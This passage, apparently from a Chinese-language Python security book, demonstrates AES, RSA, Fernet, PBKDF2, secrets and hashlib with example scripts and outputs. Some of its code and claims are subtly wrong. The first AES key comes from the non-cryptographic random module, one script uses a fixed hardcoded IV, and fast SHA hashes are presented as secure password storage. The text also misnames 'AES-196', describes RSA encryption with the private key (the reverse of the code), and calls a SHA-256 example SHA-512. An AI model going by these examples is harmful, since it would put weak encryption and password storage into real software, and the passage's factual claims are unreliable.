另一个值得分析的有趣算法是 AES，它与 DES 的主要区别在于它提供了使用不同密钥大小进行加密的可能性。

## 使用 AES 算法加密和解密

高级加密标准 (AES) 是一种分组加密算法，如今被采纳为通信中的加密标准。AES 算法每个块的大小为 128 位，密钥可以是 128、192 或 256 位。AES-256 是行业标准的加密算法，用于企业、商业和公共领域。在主要的加密模式中，我们可以强调以下几点：

- **密码块链接 (CBC)：** 在此模式下，每个明文块在加密之前都会与前一个密文块进行异或操作。这样，每个密文块都依赖于到目前为止处理的所有明文。使用此模式时，我们通常使用 IV 来使每条消息唯一。
- **电子密码本 (ECB)：** 在此模式下，消息被分成块，每个块使用相同的密钥单独加密。这种方法的缺点是，相同的明文块可能对应相同的密文块，因此你可以识别这些模式并从密文中发现明文。因此，如今在应用程序中不建议将其用作加密模式。
- **伽罗瓦/计数器模式 (GCM)：** 这是一种用于块大小为 128 位的分组密码的操作模式。AES-GCM 因其良好的性能以及能够利用处理器中的硬件加速增强而变得非常流行。此外，得益于初始化向量的使用，我们可以随机化密钥的生成，以改进使用相同密钥加密两条消息的过程。

要使用 AES 等加密算法，你需要从 Crypto.Cipher.AES 子模块导入它。由于 pycryptodome 的块级加密 API 非常底层，它只接受 16、24 或 32 字节长的密钥，分别用于 AES-128、AES-196 和 AES-256。密钥越长，加密越强。

因此，你需要确保数据长度是 16 字节的倍数。我们的 AES 密钥需要是 16、24 或 32 字节长，我们的 IV 需要是 16 字节长。它将使用 random 和 string 模块生成。你可以在 pycryptodome 文件夹内的 pycryptodome_AES_CBC.py 文件中找到以下代码：

```
from Crypto.Cipher import AES
import binascii,os
import random, string
key = ''.join(random.choice(string.ascii_uppercase + string.ascii_lowercase + string.digits) for _ in range(16))
```

print('密钥:', key)
encryptor = AES.new(key.encode("utf8"), AES.MODE_CBC, 'This is an IV-12'.encode("utf8"))
decryptor = AES.new(key.encode("utf8"), AES.MODE_CBC, 'This is an IV-12'.encode("utf8"))

def aes_encrypt(plaintext):
    ciphertext = encryptor.encrypt(plaintext)
    return ciphertext

def aes_decrypt(ciphertext):
    plaintext = decryptor.decrypt(ciphertext)
    return plaintext

encrypted = aes_encrypt('This is the secret message'.encode("utf8"))
decrypted = aes_decrypt(encrypted)
print("加密消息 :", encrypted)
print("解密消息 :", decrypted.decode())

前面的脚本使用AES加密数据，因此它首先导入AES模块。`AES.new()`代表初始化AES算法的方法构造函数，它接受三个参数：加密密钥、加密模式和IV。

要加密消息，我们对明文消息使用`encrypt()`方法；要解密，则对密文使用`decrypt()`方法。

```
$ python pycryptodome_AES_CBC.py
Key: WqEMbj2ijcHAeZAZ
Encrypted message : b'\xc7\xe5E\x00\x0e\x88\x91\xe6\xc4$\xf5H\xa9C!\xa63\x1c\xc01\xf9Pm\xca\x85Q\x10\x11\x8e\x02\xf6\x83'
Decrypted message : This is the secret message
```

我们可以通过使用Random子模块生成初始化向量，以及通过PBKDF2子模块生成密钥来改进前面的脚本。PBKDF2允许从一个称为salt的随机数、密钥大小和迭代次数生成一个随机密钥。你可以在pycryptodome文件夹内的`AES_encrypt_decrypt_PBKDF2.py`文件中找到以下代码：

```
from Crypto.Cipher import AES
from Crypto.Protocol.KDF import PBKDF2
from Crypto import Random
# key has to be 16, 24 or 32 bytes long
key="secret-key-12345"
iterations = 10000
key_size = 16
salt = Random.new().read(key_size)
iv = Random.new().read(AES.block_size)
derived_key = PBKDF2(key, salt, key_size, iterations)
encrypt_AES = AES.new(derived_key, AES.MODE_CBC, iv)
# Fill with spaces the user until 32 characters
message = "This is the secret message        ".encode("utf8")
ciphertext = encrypt_AES.encrypt(message)
print("Cipher text: " , ciphertext)
decrypt_AES = AES.new(derived_key, AES.MODE_CBC, iv)
message_decrypted =  decrypt_AES.decrypt(ciphertext)
print("Decrypted text: ",  message_decrypted.strip().decode())
```

在前面的代码中，我们使用PBKDF2算法生成一个随机密钥，用于加密和解密。`ciphertext`变量指的是加密数据的结果，而`message_decrypted`指的是解密数据的结果。

我们还可以看到PBKDF2算法需要一个交替的salt和迭代次数。随机的salt值将防止针对密钥的暴力破解过程，并且应该与密码哈希一起存储，建议每个密码使用一个salt值。关于迭代次数，建议使用较高的数值，以使可能攻击后的解密过程更加困难。

AES算法提供的另一种可能性是使用数据块（也称为片段或分块）加密文件。

## 使用AES进行文件加密

AES加密要求每个块的大小是16字节的倍数。因此，我们以分块方式读取、加密和写入数据。分块大小需要是16的倍数。以下脚本加密和解密用户选择的文件。

你可以在pycryptodome文件夹内的`AES_encrypt_decrypt_file.py`文件中找到以下代码：

```
def encrypt_file(key, filename):
    chunk_size = 64*1024
    output_filename = filename + '.encrypted'
    # Random Initialization vector
    iv = Random.new().read(AES.block_size)
    #create the encryption cipher
    encryptor = AES.new(key, AES.MODE_CBC, iv)
    #Determine the size of the file
    filesize = os.path.getsize(filename)
    #Open the output file and write the size of the file.
    #We use the struct package for the purpose.
    with open(filename, 'rb') as inputfile:
        with open(output_filename, 'wb') as outputfile:
            outputfile.write(struct.pack('<Q', filesize))
            outputfile.write(iv)
            while True:
                chunk = inputfile.read(chunk_size)
                if len(chunk) == 0:
                    break
                elif len(chunk) % 16 != 0:
                    chunk += bytes(' ','utf-8') * (16 - len(chunk) % 16)
                outputfile.write(encryptor.encrypt(chunk))
```

在前面的脚本中，我们定义了使用AES算法加密文件的函数。首先，我们初始化初始化向量和AES加密方法。然后，我们使用16字节倍数的块读取文件，目的是逐块加密文件。

对于解密，我们需要反转前面的过程，以便使用AES解密文件：

```
def decrypt_file(key, filename):
    chunk_size = 64*1024
    output_filename = os.path.splitext(filename)[0]
    #open the encrypted file and read the file size and the initialization
    #vector.
    #The IV is required for creating the cipher.
    with open(filename, 'rb') as infile:
        origsize = struct.unpack('<Q', infile.read(struct.calcsize('Q')))[0]
        iv = infile.read(16)
        #create the cipher using the key and the IV.
        decryptor = AES.new(key, AES.MODE_CBC, iv)
        #We also write the decrypted data to a verification file,
        #so we can check the results of the encryption
        #and decryption by comparing with the original file.
        with open(output_filename, 'wb') as outfile:
            while True:
                chunk = infile.read(chunk_size)
                if len(chunk) == 0:
                    break
                outfile.write(decryptor.decrypt(chunk))
            outfile.truncate(origsize)
```

在前面的脚本中，我们定义了使用AES算法解密文件的函数。首先，我们打开加密文件并读取文件大小和初始化向量。然后，我们将解密数据写入一个验证文件，以便我们可以检查加密结果。

以下代码代表我们的主函数，它为用户提供加密或解密文件内容的可能性：

```
import getpass
def main():
    choice = input("do you want to (E)ncrypt or (D)ecrypt?: ")
    if choice == 'E':
        filename = input('file to encrypt: ')
        password = getpass.getpass()
        encrypt_file(getKey(password.encode("utf8")), filename)
        print('done.')
    elif choice == 'D':
        filename = input('file to decrypt: ')
        password = getpass.getpass()
        decrypt_file(getKey(password.encode("utf8")), filename)
        print('done.')
    else:
        print('no option selected.')
if __name__ == "__main__":
    main()
```

这将是前面脚本的输出，其中我们有加密和解密用户输入文件的选项：

```
$ python AES_encrypt_decrypt_file.py
do you want to (E)ncrypt or (D)ecrypt?: E
file to encrypt: file.txt
password:
done.
```

当用户加密文件时，前面脚本的输出将生成一个名为`file.txt.encrypted`的文件，其中包含与原始文件相同的内容，但信息不可读。

我们将继续分析不同的加密算法，例如RSA算法，它使用非对称公钥方案进行加密和解密。

## 使用pycryptodome生成RSA签名

RSA是一种于1979年开发的公钥加密系统，广泛用于保护数据传输。非对称加密有两个主要用例：身份验证和机密性。

使用非对称加密时，消息可以用私钥签名，然后任何拥有公钥的人都可以验证该消息是由拥有相应私钥的人创建的。这可以与身份验证系统结合使用，以确定哪个实体持有该私钥，从而提供身份验证。

非对称或公钥加密的优势在于，它还提供了一种确保消息未被篡改且真实的方法。在数据签名的情况下，发送者使用其私钥对数据进行签名，接收者使用发送者的公钥进行验证。

在下面的示例中，我们使用RSA算法通过公钥和私钥进行加密和解密。你可以在pycryptodome文件夹内的`RSA_generate_pair_keys.py`文件中找到以下代码：

```
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_OAEP
from Crypto.Hash import SHA256
from Crypto.Signature import PKCS1_v1_5
def generate(bit_size):
    keys = RSA.generate(bit_size)
    return keys
def encrypt(public_key, data):
    cipher = PKCS1_OAEP.new(public_key)
```

return cipher.encrypt(data)
def decrypt(private_key, data):
    cipher = PKCS1_OAEP.new(private_key)
    return cipher.decrypt(data)
if __name__ == "__main__":
    keys = generate(2048)

应用RSA的第一步是生成公钥和私钥对。在前面的代码中，我们使用`generate()`方法生成密钥对，并将密钥长度作为参数传入。建议密钥长度至少为2048位。

接下来，我们使用`publickey()`方法导出公钥，并使用`decode()`方法以UTF-8格式导出公钥。PEM是一种基于文本的编码类型，如果你想通过电子邮件等服务共享密钥，通常会使用这种格式：

```
print("Public key:")
print(keys.publickey().export_key('PEM').decode(), end='\n\n')
with open("public.key", 'wb') as file:
    file.write(keys.publickey().export_key())
print("Private Key:")
print(keys.export_key('PEM').decode())
with open("private.key", 'wb') as file:
    file.write(keys.export_key('PEM'))
```

我们可以使用RSA创建消息签名。有效的签名只能通过访问RSA私钥来生成，因此可以使用相应的公钥进行验证：

```
text2cipher = "text2cipher".encode("utf8")
hasher = SHA256.new(text2cipher)
signer = PKCS1_v1_5.new(keys)
signature = signer.sign(hasher)
verifier = PKCS1_v1_5.new(keys)
if verifier.verify(hasher, signature):
    print('The signature is valid!')
else:
    print('The message was signed with the wrong private key or modified')
```

在前面的代码中，我们执行了一个使用公钥进行的签名验证。最后，我们使用公钥加密数据，使用私钥解密数据：

```
encrypted_data = encrypt(keys.publickey(),text2cipher)
print("Text encrypted:",encrypted_data)
decrypted_data = decrypt(keys,encrypted_data)
print("Text Decrypted:",decrypted_data.decode())
```

这将是前面生成公钥和私钥的脚本的输出：

```
$ python RSA_generate_pair_keys.py
Public key:
-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAxYLEDHfAoqZj8i3k85pQ
D3j96KFL4iQp0IfQ68nCHlacaZORc4dWTBrLsKtyk1oqyfPqN0KdrE/a3TXecG2u
nqYozmwCTm+6VhskmvKqtP2z4Si1X1vqB56/FKWkU0H8aaLAvuTqCxId2kQJLj/g
ZdI0WtT8lkjYjJqzchf9iXlkPJIEw6S HH0rr0fukyms10AwafSlWbQUnwHQ0a0z
5YWi0qWwoOmN5sRuvNHj4TW50QURsZixL Tb0bfsAzAgluQyc+fYuvmZpPyAiIj0a
v8ED8nRPNozt9qZn9kSn+4pd6w0JYWxXwGfIKiT9EQ/vP/fioOldJIQiX+caJdqV
dQIDAQAB
-----END PUBLIC KEY-----
Private Key:
-----BEGIN RSA PRIVATE KEY-----
MIIEowIBAAKCAQEAxYLEDHfAoqZj8i3k8 5pQD3j96KFL4iQp0IfQ68nCHlacaZOR
c4dWTBrLsKtyk1oqyfPqN0KdrE/a3TXecG2unqYozmwCTm+6VhskmvKqtP2z4Si
...
-----END RSA PRIVATE KEY-----
The signature is valid!
Text encrypted:
b"\x1c\x13\xf5\xf3\x9e\xa3\xcc\xfa\xb9\xaf\x80($\x0b\xea.\xf2s/\x95RbF\nx99BR\x11\xab\xf0\x85\xc4gIu\x0e\xb9\x97\x1e\x81\xf5\x826\xc4\x8f\xdfU\nxcd28eB\x0f%\xf3X'\xb8\xb1B\xe7\xdf\x02\xd6\xc4\xbfvf\x87\x1e\x8b\xbcW0]\nx98\xd6\x8e\xd9M\xb9g\xb4\x05\x08\x98V0\x9b\xddU\xa6\xd3\xee\xf8Seg+Op\nxd6fj\xd1\x9duT\xf5\xca\x88\xb2q&\xc1(*\x0d\xda\x18\xcd\xe5Ic/\xf5'\xa1\n\xacEriF\xb1\xdb\x12\x14\x8e\x93D\xa8\xc5\xc5\xea\xac\xcd;\x0fY\xc0\xcd\nxce\xcc\xae\x8f_\x13 \xb6\xe9\x99\x11\xf1\x96\x89\xfd\xbd\xd9\xcaQ4!j\nx07\xd6\xd7@l\xf1\x16\xc6\xc6w\xce\xb1\x17\xcf\xa4\xb8\xa8\xd1\x06' \xdb\nx85\x1e\xa8\x93\xecNL\xffK\xb8hz\xac\xa3\xeb\x92\x101\x97\xd8\xa9\xf9U\nxd9\xec\x1f)\xfb47\xc4v\xe9\xf7o\xb8\xedT\xff\xa1x ;\x028W\x894YA\xe8\nxc4\xbe\x97\xd1\x97\x07"
```

Text Decrypted: text2cipher

在前面的输出中，我们可以看到RSA生成的公钥和私钥以及签名的验证。

在下面的示例中，我们使用非对称加密来生成公钥和私钥，并使用Crypto.PublicKey模块中的PKCS1_OAEP包进行加密和解密。你可以在pycryptodome文件夹中的pycryptodome_RSA.py文件中找到以下代码：

```
from Crypto.Cipher import PKCS1_OAEP
from Crypto.PublicKey import RSA
import sys
bit_size = int(sys.argv[1])
key_format = sys.argv[2]
message = sys.argv[3]
key = RSA.generate(bit_size)
print("Generating Public Key....")
publicKey = key.publickey().exportKey(key_format)
print("Generating Private Key....")
privateKey = key.exportKey(key_format)
message = str.encode(message)
RSApublicKey = RSA.importKey(publicKey)
OAEP_cipher = PKCS1_OAEP.new(RSApublicKey)
encryptedMsg = OAEP_cipher.encrypt(message)
print('Encrypted text:', encryptedMsg)
RSAprivateKey = RSA.importKey(privateKey)
OAEP_cipher = PKCS1_OAEP.new(RSAprivateKey)
decryptedMsg = OAEP_cipher.decrypt(encryptedMsg)
print('The original text:', decryptedMsg.decode())
```

在前面的代码中，我们使用Python的PKCS1_OAEP包进行加密和解密，这是一种由RSA发布的最优非对称加密填充方案，比简单的原始RSA密码更安全。

要执行OAEP方案，我们首先需要生成PKCS1_OAEP_Cipher对象，然后调用PKCS1_OAEP_Cipher.encrypt()和PKCS1_OAEP_Cipher.decrypt()方法来使用该方案加密或解密文本。如果输入文本是字符串类型，我们首先需要将其转换为字节字符串。

这些结果将是前面脚本的输出，其中我们生成公钥和私钥，使用私钥加密消息，并使用公钥解密消息。

要执行前面的脚本，我们需要将密钥大小作为第一个参数传递，例如2048位，将公钥和私钥的文件格式作为第二个参数传递。第三个参数对应要加密的消息。

```
$ python pycryptodome_RSA.py 2048 PEM "this is the secret message"
Generating Public Key....
Generating Private Key....
Encrypted text: b't\x8c\x99du7\xdb\xea\xbbB\xd2\xdc\xb1\xda%\xe3\x05I[LO\xa7^\xe7\x12\xaaI\xe6\xca\n\x16(\xb0^\xa6*\xcdh\x99\xee\xd0\x83\xa9\xb9\xdcyas\x88!b:\xe1\xb8\xe1\x92\xd5\xb0Z\xf7\xbbq0\xf7.~UV\xc2\x8bRR\xc5\xa4.9\n\xeb\xca\x0c\x17\x9c7~I\xeag\x12$|kH\xa1(\x9b\xbd\x9b!\x88\xb7pV!\x8e\r\x95\x03\xc8\xff1\x8f#e\x8e\xa6HL%\xf6\xe6\xa9^\xf1Y\xa8\xad\x9dh\xfc\x0e\xf9\x19\x9a6\xe1\xd9\xd2\x16\xca\x8d\xcd8\x16\xeeb0\xe4\x97_\xee\x965^\x83\xa0\x80(\x93\xfb\x9dsd\xd7\xf6\xf4\xcc\xc9\xc2G'\x96\x83\x07z\xe2"\xc3\x00\xc9\x10\x03k\x13X\xf9\xdbj\n\xdc\xe6\xb3**\xf3\xdf\xc8\r\x99N\xcb[!\xb0&\xf4\xd2\x10!\x92\x80k|\xf9\x9d\xeb8\xe6\xd0E\x94(\x16\xae\x17\xe0\x08q\xfe[\xcd\x9f\xc8\x9c\xa3?\xae\x05w\x0eM\xd9\xe9\xbe\n\xc5\x80,\x9a\x0b\x98\xea\xb7e\xe8'
The original text: this is the secret message
```

现在我们已经回顾了pycryptodome模块，接下来我们将分析cryptography模块作为加密和解密数据的替代方案。

## 使用cryptography加密和解密信息

在本节中，我们将回顾cryptography模块，用于使用AES等算法加密和解密数据。

## cryptography模块简介

**cryptography** (https://pypi.org/project/cryptography) Python模块可在PyPI仓库中找到。使用pip安装它：

```
$ pip install cryptography
```

cryptography相对于其他加密模块（如pycryptodome）的主要优势在于，它在执行加密操作时提供了卓越的性能。

该模块包括用于常见加密算法的高级和低级接口，例如对称密码、消息摘要和密钥派生函数。例如，我们可以使用fernet包进行对称加密。

## 使用fernet包进行对称加密

cryptography是一个Python包，可用于实现对称密钥加密。对称密钥加密意味着我们在加密和解密过程中使用相同的密钥。

对称密钥加密是加密字符串的一种简单方法。唯一的缺点是它相对安全性较低；因此，任何有权访问密钥的人都可以读取密文。

**Fernet** 是对称加密的一种实现，并保证在没有密钥的情况下无法篡改或读取加密消息。有关此类的更多信息，请参阅官方文档：https://cryptography.io/en/latest/fernet。

要生成密钥，我们可以使用Fernet接口中的`generate_key()`方法。以下代码使用cryptography包函数在Python中加密字符串。你可以在cryptography文件夹中的encrypt_decrypt_message.py文件中找到以下代码：

```
from cryptography.fernet import Fernet
key = Fernet.generate_key()
cipher_suite = Fernet(key)
print("Key "+str(cipher_suite))
message = "Secret message".encode("utf8")
cipher_text = cipher_suite.encrypt(message)
plain_text = cipher_suite.decrypt(cipher_text)
print("Cipher text: "+str(cipher_text.decode()))
print("Plain text: "+str(plain_text.decode()))
```

这是前面脚本的输出：

```
$ python encrypt_decrypt_message.py
Key <cryptography.fernet.Fernet object at 0x7f29a2bf37b8>
Cipher text: gAAAAABfcg1bXHiFG4VIGuH7tnI4dwXBMTi22TmF7Kpp9lcPyvqjbvhQNVa2EF8GDroth1uhwp3M8nBB6kd4MBXD7aUeJuFtwA==
Plain text: Secret message
```

在前面的代码中，我们从 `cryptography.fernet` 模块导入了 Fernet。接下来，我们生成一个加密密钥，该密钥将同时用于加密和解密。Fernet 类使用该加密密钥进行实例化，并通过创建该类的实例来加密字符串。最后，通过使用 Fernet 类的实例进行解密。

我们可以通过添加将密钥保存到文件中的功能来改进前面的脚本，以便在加密和解密函数中使用此密钥。为此任务，我们需要导入 Fernet 类并开始生成对称加密/解密所需的密钥。你可以在 `cryptography` 文件夹内的 `encrypt_decrypt_message_secret_key.py` 文件中找到以下代码：

```python
from cryptography.fernet import Fernet

def generate_key():
    key = Fernet.generate_key()
    with open("secret.key", "wb") as key_file:
        key_file.write(key)

def load_key():
    return open("secret.key", "rb").read()
```

在前面的代码中，我们定义了 `generate_key()` 函数，该函数生成一个密钥并将其保存到 `secret.key` 文件中。第二个函数 `load_key()` 从 `secret.key` 文件中读取先前生成的密钥：

```python
def encrypt_message(message):
    key = load_key()
    encoded_message = message.encode()
    fernet = Fernet(key)
    encrypted_message = fernet.encrypt(encoded_message)
    return encrypted_message
```

在前面的代码中，我们定义了 `encrypt_message()` 函数，该函数使用 Fernet 对象及其 `encrypt()` 方法加密作为参数传递的消息。
第二个函数解密加密的消息。要解密消息，我们只需调用 Fernet 对象的 `decrypt()` 方法。

```python
def decrypt_message(encrypted_message):
    key = load_key()
    fernet = Fernet(key)
    decrypted_message = fernet.decrypt(encrypted_message)
    return decrypted_message.decode()
```

主程序只是使用硬编码的消息调用前面的函数来测试加密和解密方法。

```python
if __name__ == "__main__":
    generate_key()
    message_encrypted = encrypt_message("encrypt this message")
    print('Message encrypted:', message_encrypted)
    print('Message decrypted:', decrypt_message(message_encrypted))
```

```
$ python encrypt_decrypt_message_secret_key.py
Message encrypted: b'gAAAAABfchiQjdvMaoChmmIYE4_IgpN2e66c8fHxEz_0tUhY6TjK8zoMbXEM1sXFiBtPR1aV2Yd5FIcWuPuRsT fsGd8Au2fp_w9PCGVhteBIjMBhFFoVaQw='
Message decrypted: encrypt this message
```

我们可以使用先前生成的 `secret.key` 文件将名为 `file.txt` 的文件内容加密到 `file_encrypted.txt` 中。使用相同的密钥，我们可以解密该文件的内容。你可以在 `cryptography` 文件夹内的 `encrypt_decrypt_content_file.py` 文件中找到以下代码：

```python
from cryptography.fernet import Fernet
import os

def load_key():
    return open("secret.key", "rb").read()

def encrypt_file(file, key):
    i = Fernet(key)
    with open(file, "rb") as myfile:
        file_data = myfile.read()
        data = i.encrypt(file_data)
        print("Data encrypted:", data.decode())
    with open("file_encrypted.txt", "wb") as file:
        file.write(data)

def decrypt_file(file_encrypted, key):
    i = Fernet(key)
    with open(file_encrypted, "rb") as myfile:
        file_data = myfile.read()
        data = i.decrypt(file_data)
        print("Data decrypted:", data.decode())

if __name__ == '__main__':
    file = 'file.txt'
    file_encrypted = 'file_encrypted.txt'
    key = load_key()
    encrypt_file(file, key)
    decrypt_file(file_encrypted, key)
```

执行前面的脚本时，我们可以看到如何生成一个包含来自 `file.txt` 的加密内容的新文件。

```
$ python encrypt_decrypt_content_file.py
Data encrypted: gAAAAABkNHgLoKfufI0WXKPjI_zPQ-_mnOwWvAjpnQJ15RSMHVz1jBxD5_IsTcget0sJ5eH0siwCY1o46I20CFrzHvRd0_QFpQ==
Data decrypted: file content
```

使用 Fernet 的另一种方式是在初始化参数构造函数中传递一个密钥。该密钥可以使用称为 PBKDF2 的算法从密码派生，该算法提供了通过密钥派生函数生成密钥的功能。

## 使用 PBKDF2 子模块进行加密

基于密码的密钥派生函数 2 (PBKDF2) 通常用于从密码派生加密密钥。有关密钥派生函数的更多信息，请访问 https://cryptography.io/en/latest/hazmat/primitives/key-derivation-functions。

在以下示例中，我们使用此函数从密码生成密钥，并使用该密钥创建我们将用于加密和解密数据的 Fernet 对象。

在加密和解密过程中，我们可以使用使用 PBKDF2HMAC 子模块生成的密钥初始化的 Fernet 对象。你可以在 `cryptography` 文件夹内的 `encrypt_decrypt_PBKDF2HMAC.py` 文件中找到以下代码：

```python
from cryptography.fernet import Fernet
from cryptography.hazmat.backends import default_backend
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
import base64
import os

password = "password".encode("utf8")
salt = os.urandom(16)
pbkdf = PBKDF2HMAC(
    algorithm=hashes.SHA256(),
    length=32,
    salt=salt,
    iterations=100000,
    backend=default_backend()
)
key = pbkdf.derive(password)
pbkdf = PBKDF2HMAC(
    algorithm=hashes.SHA256(),
    length=32,
    salt=salt,
    iterations=100000,
    backend=default_backend()
)
pbkdf.verify(password, key)
key = base64.urlsafe_b64encode(key)
fernet = Fernet(key)
token = fernet.encrypt("Secret message".encode("utf8"))
print("Token: " + str(token))
print("Message: " + str(fernet.decrypt(token).decode()))
```

在前面的代码中，我们使用 PBKDF2HMAC 子模块从密码生成密钥。我们使用 pbkdf 对象的 `verify()` 方法，该方法检查从提供的密钥派生新密钥是否生成相同的密钥，如果不匹配则引发异常。

## 使用 ciphers 包进行对称加密

`cryptography` 模块中的 `ciphers` 包提供了一个用于对称加密的类，即 `cryptography.hazmat.primitives.ciphers.Cipher` 类。Cipher 对象将 AES 等算法与 CBC 或 CTR 等模式结合。

在以下脚本中，我们可以看到一个使用 AES 算法加密然后解密内容的示例。你可以在 `cryptography` 文件夹内的 `encrypt_decrypt_AES.py` 文件中找到以下代码：

```python
import os
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.backends import default_backend

backend = default_backend()
key = os.urandom(32)
iv = os.urandom(16)
cipher = Cipher(algorithms.AES(key), modes.CBC(iv), backend=backend)
encryptor = cipher.encryptor()
print(encryptor)
message_encrypted = encryptor.update("a secret message".encode("utf8"))
print("Cipher text: " + str(message_encrypted))
cipher_text = message_encrypted + encryptor.finalize()
decryptor = cipher.decryptor()
print("Plain text: " + str(decryptor.update(cipher_text).decode()))
```

在前面的代码中，我们使用随机生成的密钥和 CBC 模式，使用 AES 算法生成一个 cipher 对象。

```
$ python encrypt_decrypt_AES.py
<cryptography.hazmat.primitives.ciphers.base._CipherContext object at 0x7fe70b6ce630>
Cipher text: b'&;\x91b\xb3\xd7]\x88U[\x1e\xf6j\xf4h\x04'
Plain text: a secret message
```

在前面的输出中，我们可以看到用于加密和解密秘密消息的生成的 cipher 对象。

在以下脚本中，我们可以看到一个使用包含私钥和公钥的文件加密然后解密内容的示例。你可以在 `cryptography` 文件夹内的 `cipher_with_private_key.py` 文件中找到以下代码：

```python
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.backends import default_backend

plaintext = b'a secret message'
padding_config = padding.OAEP(
    mgf=padding.MGF1(algorithm=hashes.SHA256()),
    algorithm=hashes.SHA256(),
    label=None
)
with open('private_key.pem', 'rb') as private_key:
    private_key = serialization.load_pem_private_key(
        private_key.read(),
        password=None,
        backend=default_backend()
    )
with open('public_key.pem', 'rb') as public_key:
    public_key = serialization.load_pem_public_key(
        public_key.read(),
        backend=default_backend()
    )
ciphertext_with_public_key = public_key.encrypt(
    plaintext=plaintext,
    padding=padding_config
)
decrypted_with_private_key = private_key.decrypt(
    ciphertext=ciphertext_with_public_key,
    padding=padding_config
)
print("Encrypted message:", ciphertext_with_public_key)
print("Decrypted message:", decrypted_with_private_key)
print("Plain text:", plaintext.decode())
print(decrypted_with_private_key == plaintext)
```

## 使用 secrets 和 hashlib 模块安全地生成密钥

在本节中，我们将回顾 Python 提供的主要模块，这些模块用于以安全的方式生成密钥和密码。

## 使用 secrets 模块安全地生成密钥

secrets 模块用于生成密码学强度的随机数，适用于管理密码、用户认证、安全令牌及相关机密等数据。

通常，随机数在各种科学计算应用和密码学应用中都很常见。借助 secrets 模块，我们可以生成可靠的随机数据，供密码学操作使用。

secrets 模块的实现源自 `os.urandom()` 和 `SystemRandom()` 方法，这些方法与操作系统交互以确保密码学随机性，并可帮助你完成以下任务：

-   为安全应用生成随机令牌。
-   创建强密码。
-   为安全 URL 生成令牌。

以下指令生成一个十六进制格式的随机数：

```
>>> import secrets
>>> secrets.token_hex(20)
'ccaf5c9a22e854856d0c5b1b96c81e851bafb288'
```

secrets 模块允许我们生成一个随机且安全的密码，用作令牌或加密密钥。在以下示例中，我们生成一个随机且密码学安全的密码。你可以在 secrets 文件夹内的 `generate_password.py` 文件中找到以下代码：

```
from secrets import choice
from string import ascii_letters, ascii_uppercase, digits
characters = ascii_letters + ascii_uppercase + digits
length = 16
random_password= ''.join(choice(characters) for character in range(length))
print("The password generated is:", random_password)
```

在前面的代码中，我们使用了 string 模块，该模块包含一些常量，表示位于 `ascii_letters` 中的小写字母、位于 `ascii_uppercase` 中的大写字母以及位于 `digits` 中的数字。了解这一点后，我们可以将这些值连接起来，创建一个包含这些连接字符的字符串。

我们定义一个长度，重要部分在于我们使用 `join` 函数，它将一个空字符串 `''` 与一个从指定长度确定的范围内选择的字符连接起来，随机选择字符 16 次。

以下可能是前面脚本的执行结果，我们生成一个长度为 16 个字符的密码，组合了字符和数字：

```
$ python generate_password.py
The password generated is: VYiRK2ZVoxOC3HJm
```

在以下示例中，我们创建一个 16 个字符长的字母数字密码，满足以下每个要求：一个小写字母、一个大写字母、一个数字和一个特殊字符。你可以在 secrets 文件夹内的 `generate_secure_url.py` 文件中找到以下代码：

```
import secrets
import string
def generateSecureURL():
    src = string.ascii_letters + string.digits + string.punctuation
    password = secrets.choice(string.ascii_lowercase)
    password += secrets.choice(string.ascii_uppercase)
    password += secrets.choice(string.digits)
    password += secrets.choice(string.punctuation)
    for i in range (16):
        password += secrets.choice(src)
    print ("Strong password:", password)
    secureURL = "https://www.domain.com/auth/reset="
    secureURL += secrets.token_urlsafe(16)
    print("Token secure URL:", secureURL)
if __name__ == "__main__":
    generateSecureURL()
```

在前面的代码中，我们使用 `token_urlsafe()` 方法生成一个令牌安全的 URL，该方法提供一个特定长度的安全文本字符串用于 URL。以下可能是前面脚本的执行结果，我们生成一个密码和一个令牌安全的 URL：

```
$ python generate_secure_url.py
Strong password: sT5\Dv3lR{Efl{o]Uk<v
Token secure URL: https://www.domain.com/auth/reset=YdvkTXk7b_h7CDBh0-VL7A
```

我们将继续分析 hashlib 模块 (https://docs.python.org/3.10/library/hashlib.html)，用于与生成安全密码和检查文件哈希相关的不同任务。

## 使用 hashlib 模块安全地生成密钥

目前，任何需要存储用户数据的项目都使用一种或多种算法进行加密，这允许隐藏或保护某些信息。在大多数需要注册的网站上，密码是加密的，并存储一个哈希值（结果）而不是原始文本。

hashlib 模块允许我们以安全的方式获取密码的哈希值，并帮助我们使哈希攻击难以实施。你可以在 hashlib 文件夹内的 `hash_password.py` 文件中找到以下代码：

```
import hashlib
password = input("Password:")
hash_password = hashlib.sha512(password.encode())
print("The hash password is:")
print(hash_password.hexdigest())
```

前面的代码创建了一个 SHA-512 格式的密码。输入被转换为字符串，并调用 `hashlib.sha512()` 方法对字符串进行哈希处理。最后，使用 `hexdigest()` 方法获取哈希值。以下可能是前面脚本的执行结果，我们使用 SHA-512 算法生成一个哈希值：

```
$ python hash_password.py
Password:password
The hash password is:
b109f3bbbc244eb82441917ed06d618b9008dd09b3befd1
b5e07394c706a8bb9898b1d7785e5976ec049b46df5f1326
af5a2ea6d103fd07c95385ffab0cacbc86
```

我们可以通过在密码生成哈希时添加盐值来改进前面的示例。盐值是一个随机数，你可以将其用作对输入密码进行哈希处理的单向函数的附加输入。你可以在 hashlib 文件夹内的 `generate_check_password.py` 文件中找到以下代码：

```
import uuid
import hashlib
def hash_password(password):
    # uuid is used to generate a random number
    salt = uuid.uuid4().hex
    return hashlib.sha256(salt.encode() + password.encode()).hexdigest() + ':' + salt
def check_password(hashed_password, user_password):
    password, salt = hashed_password.split(':')
    return password == hashlib.sha256(salt.encode() + user_password.encode()).hexdigest()
new_pass = input('Enter your password: ')
hashed_password = hash_password(new_pass)
print('The password hash: ' + hashed_password)
old_pass = input('Enter again the password for checking: ')
if check_password(hashed_password, old_pass):
    print("Password is correct")
else:
    print("Passwords doesn't match")
```

在前面的代码中，我们检查输入的两个密码是否相同。为此任务，`hash_password()` 方法执行 `generate_password()` 方法的逆过程。

以下是前面脚本执行的示例，我们生成并检查由 **SHA-512** 算法生成的密码哈希值：

```
$ python generate_check_password.py
Enter your password: password
